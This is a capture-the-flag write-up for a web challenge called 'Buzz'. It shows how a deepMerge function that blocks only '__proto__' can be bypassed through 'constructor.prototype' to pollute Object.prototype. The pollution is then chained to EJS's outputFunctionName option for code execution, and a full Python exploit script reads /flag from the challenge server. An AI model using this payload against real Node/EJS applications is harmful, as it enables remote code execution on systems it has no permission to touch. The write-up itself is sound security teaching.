# Buzz (234 points)

**Category:** Web  
**Author:** 0x1_man  

## Challenge Description

```
buzz buzz buzz
```
We have an express web app with a worspace management system
## Files Provided
I downloaded the given files
- `server.js` -
- `views/index.ejs` - Homepage
- `views/workspace.ejs` - Workspace display template using EJS rendering
- `package.json` 

## Initial Analysis
After messing around, I figured the application:
1. Creates workspaces with custom settings in JSON
2. Exposes the workspace configs through `/api/workspace/:id`

`server.js` contained a `deepMerge()` function that merged settings into the workspace:

```javascript
function deepMerge(target, source) {
    for (const key in source) {
        if (key === '__proto__') continue;  // Blocked!

        if (typeof source[key] === 'object' && source[key] !== null && !Array.isArray(source[key])) {
            if (target[key] == null) {
                target[key] = {};
            }
            deepMerge(target[key], source[key]);
        } else {
            target[key] = source[key];
        }
    }
    return target;
}
```

### First Impressions

It appeared to be a **Prototype Pollution** vulnerability because:
- `deepMerge()` blocked `__proto__` but not `constructor.prototype`
- accessing `target["constructor"]` on a plain `{}`, returned the  `Object` constructor
- This check `target[key] == null` returned `false` because `Object` is truthy
- Thus you can pollute `Object.prototype`

The EJS templating engine in `workspace.ejs` renders workspace data:
```ejs
<pre><%= JSON.stringify(workspace, null, 2) %></pre>
```

EJS has known RCE vectors through prototype pollution of `outputFunctionName` option.

## Approach

### Attempt 1: Direct __proto__ Pollution

**What we tried**: 
```javascript
{
    "__proto__": {
        "isAdmin": true
    }
}
```

**Result**: Blocked by the `if (key === '__proto__') continue;` check.

**Learnings**: Need to find an alternative pollution vector.

### Attempt 2: constructor.prototype Pollution

**What I tried**:
```javascript
{
    "constructor": {
        "prototype": {
            "isAdmin": true
        }
    }
}
```

**Result**: Success! The `constructor` key passes through 

## Solution

### Step 1: Craft the Prototype Pollution Payload

The key insight: EJS's `outputFunctionName` option can be set via prototype pollution to execute arbitrary JavaScript during template rendering.

```python
settings = {
    "constructor": {
        "prototype": {
            "outputFunctionName": 'x;var fs=require("fs");console.log(fs.readFileSync("/flag","utf8"));//'
        }
    }
}
```

### Step 2: Send the Pollution Request

```python
import requests

BASE_URL = "http://challs.wreckctf.com:8080"

# Pollute Object.prototype
resp = requests.post(f"{BASE_URL}/api/workspace", json={
    "id": "exploit",
    "settings": {
        "constructor": {
            "prototype": {
                "outputFunctionName": 'x;var fs=require("fs");try{console.log(fs.readFileSync("/flag","utf8"));}catch(e){console.log("no /flag");}//'
            }
        }
    }
})
```

### Step 3: Trigger RCE by Viewing the Workspace

When the workspace is rendered, EJS processes the template with our polluted `outputFunctionName`:

```python
# Trigger RCE
resp = requests.get(f"{BASE_URL}/api/workspace/exploit")

# Extract flag from response
import re
match = re.search(r'wreck\{[^}]+\}', resp.text)
flag = match.group(0)
```

### Full Exploit Script

```python
#!/usr/bin/env python3
import requests
import re

BASE_URL = "http://challs.wreckctf.com:8080"

payload = 'x;var fs=require("fs");try{console.log(fs.readFileSync("/flag","utf8"));}catch(e){console.log("no /flag");}//'

settings = {
    "constructor": {
        "prototype": {
            "outputFunctionName": payload
        }
    }
}

# Pollute
resp = requests.post(f"{BASE_URL}/api/workspace", json={
    "id": "pwned",
    "settings": settings
})

# Trigger
resp = requests.get(f"{BASE_URL}/api/workspace/pwned")

# Extract flag
match = re.search(r'wreck\{[^}]+\}', resp.text)
print(f"[!] FLAG: {match.group(0)}")
```

## Flag

```
wreck{pr0t0typ3_p0llut10n_t0_rce_v14_3js}
```

### Why This Works

1.  JavaScript objects inherit from `Object.prototype`. When we pollute `Object.prototype`, ALL objects inherit the polluted properties.

2. EJS checks `opts.outputFunctionName` during template compilation. When this option exists, it's used to generate the output function code.

3. The `deepMerge()` function has a flawed check:
   ```javascript
   if (key === '__proto__') continue;  // Only blocks __proto__
   if (target[key] == null) { ... }    // Fails for inherited properties
   ```
   
   When `key = "constructor"`:
   - `target["constructor"]` returns `Object` (inherited, not own property)
   - `Object == null` is `false`
   - Recursion proceeds into `constructor.prototype`
   - `Object.prototype` gets modified
## References

- [Prototype Pollution in Node.js](https://learn.snyk.io/lesson/prototype-pollution/)
- [EJS RCE via Prototype Pollution](https://github.com/mde/ejs/issues/553)
- [Node.js Prototype Pollution Attacks](https://nodejs.org/en/security/guides/avoiding-prototype-pollution/)

---
